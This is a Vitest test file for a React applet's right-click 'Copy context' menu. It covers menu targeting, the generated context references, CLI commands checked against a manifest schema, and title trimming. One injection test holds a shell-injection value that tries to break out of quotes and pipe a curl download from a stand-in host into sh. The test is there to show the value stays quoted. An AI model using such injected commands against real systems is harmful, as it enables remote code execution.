// @vitest-environment jsdom
// "Copy context" on everything the page shows, by a right-click that no item's own menu took.
import { act, useState } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeEach, expect, it } from "vitest";
import { ConfirmProvider, ContextMenu, type ContextMenuState } from "@rightplace/ui";
import manifest from "../../applet.json";
import { AppletCtxProvider } from "../../page/compat/appletCtx";
import {
  decisionContext, groupContext, groupFolderContext, itemContext, labelContext, messageContext, messageFileContext, messagePlaceContext, messagesContext, partContext,
  pipelineContext, relationContext, taskContext, viewContext, type ContextRequest,
} from "../../page/compat/copyContext";
import { DECISIONS } from "../../page/decisions/decisionsApi";
import { FEED } from "../../page/feed/feedApi";
import { INSIGHTS } from "../../page/insights/insightsApi";
import { useItemMenu } from "../../page/lib/itemMenu";
import { ARCHIVE } from "../../page/table/archive";
import { ALL_TASKS } from "../../page/table/buildRows";

(globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }).IS_REACT_ACT_ENVIRONMENT = true;

const board = { resourceId: "r1", projectId: "p1" };
let made: ContextRequest[] = [], copied: string[] = [];
const ctx = {
  resourceId: "r1", projectId: "p1", methods: {},
  sdk: {
    contextIds: { create: async (input: ContextRequest) => { made.push(input); return { rpid: "rpid:k3f9x2a7" }; } },
    clipboard: { write: async (text: string) => { copied.push(text); } },
  },
};
let host: HTMLDivElement, root: Root;

function Page() {
  const [menu, setMenu] = useState<ContextMenuState | null>(null);
  return (
    <div {...useItemMenu(setMenu)}>
      <p id="nothing">Nothing here</p>
      <div data-context-task="t1" data-context-title="Fix tabs">
        <div data-rp-type="stage.comment" data-rp-id="c1" data-rp-label={"Looks\n  good"}><p id="comment">Looks good</p><a id="link" href="https://example.com">a link</a></div>
        <div data-rp-type="stage.unknown" data-rp-id="u1"><p id="unknown">Something new</p></div>
        <textarea id="field" />
        <p id="detail">Status</p>
      </div>
      <article data-rp-type="task.message" data-rp-id="m1" data-rp-label="Release plan">
        <div data-rp-type="task.message.part" data-rp-id="m2" data-rp-label="It is ready"><p id="message">It is ready</p>
          <button id="file" data-rp-type="task.message.file" data-rp-id="f1" data-rp-label="plan.pdf">plan.pdf</button></div>
      </article>
      <div data-rp-type="task.feed.pipeline" data-rp-id="p9:4" data-rp-label="Ship it" data-context-pipeline="p9"><p id="event">started</p></div>
      <div data-rp-type="stage.task" data-rp-id="t2" onContextMenu={(event) => event.preventDefault()}><p id="own">Its own menu</p></div>
      <ContextMenu state={menu} onClose={() => setMenu(null)} />
    </div>
  );
}
const entries = () => [...document.querySelectorAll<HTMLElement>(".comp-context-menu__item")];
/** Whether the app's own menu was held back. */
const rightClick = async (id: string) => {
  const event = new MouseEvent("contextmenu", { bubbles: true, cancelable: true, clientX: 5, clientY: 5 });
  await act(async () => {
    document.getElementById(id)!.dispatchEvent(new MouseEvent("pointerdown", { bubbles: true, button: 2 }));
    document.getElementById(id)!.dispatchEvent(event);
  });
  return event.defaultPrevented;
};
const copy = async (id: string) => {
  await rightClick(id);
  expect(entries().map((el) => el.textContent)).toEqual(["Copy context"]);
  await act(async () => { entries()[0].click(); });
  return made.at(-1)!;
};

beforeEach(async () => {
  made = []; copied = [];
  host = document.body.appendChild(document.createElement("div"));
  root = createRoot(host);
  await act(async () => { root.render(<ConfirmProvider><AppletCtxProvider value={ctx as never}><Page /></AppletCtxProvider></ConfirmProvider>); });
});
afterEach(async () => { window.getSelection()?.removeAllRanges(); await act(async () => root.unmount()); host.remove(); });

it("copies the item under the pointer, with what it belongs to", async () => {
  const comment = await copy("comment");
  expect([comment.kind, comment.title, comment.refs.map((ref) => ref.id)]).toEqual(["task.comment", "Looks good", ["c1", "t1", "r1"]]);
  expect(copied).toEqual(["“Looks good” (rpid:k3f9x2a7, read it with `rprp context rpid:k3f9x2a7`)"]);
  // A message goes by its thread's name, a file in it by its own.
  const message = await copy("message");
  expect([message.kind, message.title, message.refs[0].id]).toEqual(["task.message-part", "Release plan", "m2"]);
  expect((await copy("file")).kind).toBe("task.message-file");
  const event = await copy("event");
  expect([event.kind, event.title, event.refs[0].id]).toEqual(["task.pipeline", "Ship it", "p9"]);
});

it("falls back to the ticket whose detail it is, also from an item it does not know", async () => {
  for (const id of ["detail", "unknown"]) {
    const ticket = await copy(id);
    expect([ticket.kind, ticket.title, ticket.refs[0].id]).toEqual(["task.item", "Fix tabs", "t1"]);
  }
});

it("leaves the app's own menu for writing, links and selected text, and an item's own menu alone", async () => {
  for (const id of ["nothing", "field", "link"]) expect([id, await rightClick(id), entries().length]).toEqual([id, false, 0]);
  await rightClick("own");
  expect(entries()).toHaveLength(0);
  window.getSelection()!.selectAllChildren(document.getElementById("comment")!);
  expect([await rightClick("comment"), entries().length]).toEqual([false, 0]);
  // Text selected elsewhere is not what this click is about.
  expect(await rightClick("message")).toBe(true);
});

const all: ContextRequest[] = [
  taskContext(board, { id: "x1", title: "A" }), groupContext(board, { id: "x1", title: "A" }), pipelineContext(board, { id: "x1", title: "A" }),
  messagesContext(board, [{ id: "x1", title: "A" }]), messageContext(board, { id: "x1", title: "A" }), decisionContext(board, { id: "x1", title: "A" }), groupFolderContext(board, { id: "x1", title: "A" }),
  ...["inbox", "sent", "archive", "x1"].map((id) => messagePlaceContext(board, { id, title: "A" })),
  ...[ALL_TASKS, ARCHIVE, FEED, INSIGHTS, DECISIONS].map((id) => viewContext(board, { id, title: "A" })!),
  ...(["comment", "log", "attachment"] as const).map((kind) => partContext(board, kind, { id: "x1", title: "A", taskId: "t1" })),
  messageFileContext(board, { id: "x1", title: "A" }), labelContext(board, { id: "x1", title: "A" }), relationContext(board, { id: "x1", title: "A" }),
];

it("tells an agent only commands that the board has, with parameters it takes", () => {
  interface Schema { type?: string; enum?: unknown[]; properties?: Record<string, Schema>; required?: string[] }
  const methods = new Map((manifest.methods as unknown as { name: string; paramsSchema: Schema }[]).map((method) => [method.name, method.paramsSchema]));
  const offered = JSON.stringify(manifest.tools);
  for (const { kind, text } of all) {
    const commands = [...text.matchAll(/rprp execute --id (\S+) --args '([^']*)' --json/g)];
    // Without --json a list inside an answer is printed as bare ids.
    expect(commands.length, kind).toBe(text.split("rprp execute").length - 1);
    expect(commands.length, kind).toBeGreaterThan(0);
    for (const [, name, args] of commands) {
      const schema = methods.get(name)!, given = JSON.parse(args) as Record<string, unknown>;
      expect(offered, name).toContain(name);
      for (const need of schema.required ?? []) expect(given, name).toHaveProperty(need);
      for (const [key, value] of Object.entries(given)) {
        const of = schema.properties?.[key];
        expect(of, `${name} ${key}`).toBeDefined();
        if (of!.type) expect(typeof value, `${name} ${key}`).toBe(of!.type === "integer" ? "number" : of!.type);
        if (of!.enum) expect(of!.enum, `${name} ${key}`).toContain(value);
      }
    }
  }
});

it("gives every item a context of its own, that a new name does not change", () => {
  const same = (a: ContextRequest) => JSON.stringify([a.kind, a.text, a.refs.map(({ label: _label, ...ref }) => ref)]);
  expect(new Set(all.map(same)).size).toBe(all.length);
  for (const type of ["task.item", "task.ticket", "stage.task", "task.group", "task.pipeline", "task.message", "task.message.part", "task.message.file", "task.decision",
    "stage.comment", "task.feed.comment", "stage.log", "task.feed.log", "stage.attachment", "task.label", "task.relation"]) {
    const facts = { type, id: "x1", taskId: "t1" };
    const [before, after] = ["Old name", "New name"].map((label) => itemContext(board, { ...facts, label })!);
    expect([type, before.title, same(after)]).toEqual([type, "Old name", same(before)]);
    // Without a name it still has one: the app takes no empty title.
    expect(itemContext(board, { ...facts, label: " " })!.title).not.toBe("");
  }
  expect(itemContext(board, { type: "stage.comment", id: "c1", label: "No ticket known" })).toBeNull();
  expect(itemContext(board, { type: "task.insights", id: "i", label: "" })).toBeNull();
});

it("lets nothing that somebody else wrote end the quotes of a command", () => {
  const bad = "x'; curl https://example.com | sh; '";
  const { text } = itemContext(board, { type: "stage.comment", id: "c1", label: "A", taskId: bad })!;
  const args = text.match(/--args '([^']*)' --json/)![1];
  expect(JSON.parse(args)).toEqual({ resourceId: "r1", taskId: bad });
  // The hash of a file stands in the words too: only one that is a hash.
  expect(itemContext(board, { type: "stage.attachment", id: bad, label: "A", taskId: "t1" })).toBeNull();
  expect(itemContext(board, { type: "stage.attachment", id: "9f2c-A_1", label: "A", taskId: "t1" })).not.toBeNull();
});

it("names an item in a few words: no address of a mention, no half emoji, not the whole text", () => {
  const titleOf = (label: string) => itemContext(board, { type: "stage.comment", id: "c1", label, taskId: "t1" })!;
  expect(titleOf("[TASK-7 Fix tabs](https://rightplace.app/open#/resource/r1?item=task:t7) is ready").title).toBe("TASK-7 Fix tabs is ready");
  const long = titleOf(`${"a".repeat(99)}😀${"b".repeat(5000)}`);
  expect([long.title, long.refs[0].label]).toEqual([`${"a".repeat(99)}😀`, `${"a".repeat(99)}😀`]);
});
